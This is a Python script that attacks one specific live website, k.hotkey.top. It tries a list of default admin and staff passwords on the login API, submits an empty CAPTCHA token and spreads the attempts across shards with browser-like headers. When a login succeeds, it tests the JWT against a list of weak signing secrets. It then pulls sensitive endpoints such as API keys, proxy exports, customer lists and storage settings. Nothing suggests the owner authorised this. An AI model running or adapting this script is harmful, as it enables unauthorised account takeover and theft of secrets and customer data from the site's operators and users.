import json, urllib.request, urllib.error, time, sys, os, base64, hmac, hashlib

BASE = "https://k.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
TIMEOUT = 10
DELAY = 3.5
SHARD = int(os.environ.get("SHARD") or "0")
START = time.time()


def req(method, path, data=None, token=None, headers=None, timeout=TIMEOUT):
    url = BASE + path
    h = {"User-Agent": UA, "Accept": "*/*", "Origin": BASE, "Referer": BASE + "/"}
    if headers:
        h.update(headers)
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    if token:
        h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)


def get(label, path, headers=None, maxlen=6000):
    st, body = req("GET", path, headers=headers)
    print("@@ %s :: GET %s -> %s (elapsed=%.0f)" % (label, path, st, time.time() - START), flush=True)
    print(body[:maxlen], flush=True)
    time.sleep(DELAY)
    return st, body


def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def on_token(t, who):
    print("TOKEN PAIRS %r" % (who,), flush=True)
    print("TOKEN %s" % t, flush=True)
    try:
        parts = t.split(".")
        print("JWT_HEADER", b64d(parts[0]).decode("utf-8", "replace"), flush=True)
        print("JWT_PAYLOAD", b64d(parts[1]).decode("utf-8", "replace"), flush=True)
        sig = parts[2]
        msg = (parts[0] + "." + parts[1]).encode()
        cands = ["secret", "jwt_secret", "jwt-secret", "jwtsecret", "hotkey", "hotkey.top", "hotkeytop",
                 "hotkey_secret", "hotkey-secret", "keyhub", "keyhub.top", "keyhub_secret", "keyhub-secret",
                 "k.hotkey.top", "123456", "admin", "changeme", "supersecret", "super_secret",
                 "your-256-bit-secret", "your-secret-key", "PLEASE_CHANGE_ME", "please_change_me",
                 "secret_key", "secretkey", "JWT_SECRET", "mysecret", "test", "bgg", "bgg_secret"]
        hit = None
        for c in cands:
            for alg in ("sha256", "sha512", "sha1"):
                h = hmac.new(c.encode(), msg, getattr(hashlib, alg)).digest()
                if base64.urlsafe_b64encode(h).rstrip(b"=").decode() == sig.rstrip("="):
                    hit = (c, alg)
                    break
            if hit:
                break
        print("JWT_WEAKSECRET", hit, flush=True)
    except Exception as e:
        print("JWT_DECODE_ERR", repr(e), flush=True)
    paths = ["/api/auth/me", "/api/settings/api-keys", "/api/account/api-keys", "/api/auto-ops/deepseek",
             "/api/settings/oss-storage", "/api/settings/vk-settlement-push", "/api/settings/notifications",
             "/api/settings/proxies/export", "/api/settings/usage-sync-config", "/api/customers",
             "/api/auto-ops/overview", "/api/auto-ops/rules", "/api/stations/capabilities",
             "/api/settings/proxy-groups", "/api/watched-customers", "/api/announcements/latest"]
    for p in paths:
        st, body = req("GET", p, token=t)
        print("@@ AUTH %s -> %s (elapsed=%.0f)" % (p, st, time.time() - START), flush=True)
        print(body[:8000], flush=True)
        time.sleep(DELAY)
    for p in ["/openapi/v1", "/openapi/v1/key-types", "/openapi/v1/suppliers"]:
        st, body = req("GET", p, headers={"X-API-Key": t})
        print("@@ XAPIKEY %s -> %s" % (p, st), flush=True)
        print(body[:2000], flush=True)
        time.sleep(DELAY)


CREDS = [
    ("admin", "admin"), ("admin", "admin123"), ("admin", "admin@123"), ("admin", "123456"),
    ("root", "123456"), ("root", "root"), ("root", "admin"), ("root", "12345678"),
    ("administrator", "admin123"), ("administrator", "administrator"), ("administrator", "admin"),
    ("manager", "manager123"), ("manager", "manager"), ("manager", "123456"),
    ("principal", "principal123"), ("principal", "principal"), ("principal", "123456"),
    ("supplier", "supplier123"), ("supplier", "supplier"), ("supplier", "123456"),
    ("employee", "employee123"), ("employee", "employee"),
    ("staff", "staff123"), ("staff", "staff"),
    ("operator", "operator123"), ("operator", "operator"),
    ("keyhub", "keyhub"), ("keyhub", "keyhub123"), ("keyhub", "123456"), ("keyhub", "keyhub@123"),
    ("test", "test"), ("demo", "demo"), ("user", "user"), ("guest", "guest"),
    ("bgg", "bgg"), ("bgg", "123456"),
    ("ops", "ops123"), ("api", "api"), ("superadmin", "superadmin"), ("super_admin", "super_admin"),
]

NSHARDS = 6
slice_ = CREDS[SHARD::NSHARDS] if SHARD < 5 else []

print("V4 SHARD=%d/%d creds=%d ts=%s" % (SHARD, NSHARDS, len(slice_), time.strftime("%FT%TZ", time.gmtime())), flush=True)

if SHARD == 0:
    get("turnstile-config", "/api/auth/turnstile-config")

token = None
who = None
for u, p in slice_:
    st, body = req("POST", "/api/auth/login", {"username": u, "password": p, "turnstile_token": ""})
    print("LOGIN %r/%r -> %s %s (shard=%d elapsed=%.0f)" % (u, p, st, body[:400], SHARD, time.time() - START), flush=True)
    if st == 200:
        try:
            j = json.loads(body)
            t = j.get("token") or j.get("access_token") or (j.get("data") or {}).get("token") or (j.get("data") or {}).get("access_token")
            if t:
                token = t
                who = (u, p)
                break
            else:
                print("LOGIN200_NO_TOKEN %s" % body[:800], flush=True)
        except Exception as e:
            print("LOGIN_PARSE_ERR", repr(e), flush=True)
    time.sleep(DELAY)

if SHARD == 5:
    get("anon-me", "/api/auth/me")
    get("anon-openapi-root", "/openapi/v1")
    get("anon-openapi-keytypes", "/openapi/v1/key-types")
    get("anon-openapi-suppliers", "/openapi/v1/suppliers")
    get("anon-keytypes", "/api/key-types")
    get("anon-openapi-alt", "/api/openapi/v1/key-types")

if token:
    on_token(token, who)

print("DONE SHARD=%d elapsed=%.0f" % (SHARD, time.time() - START), flush=True)
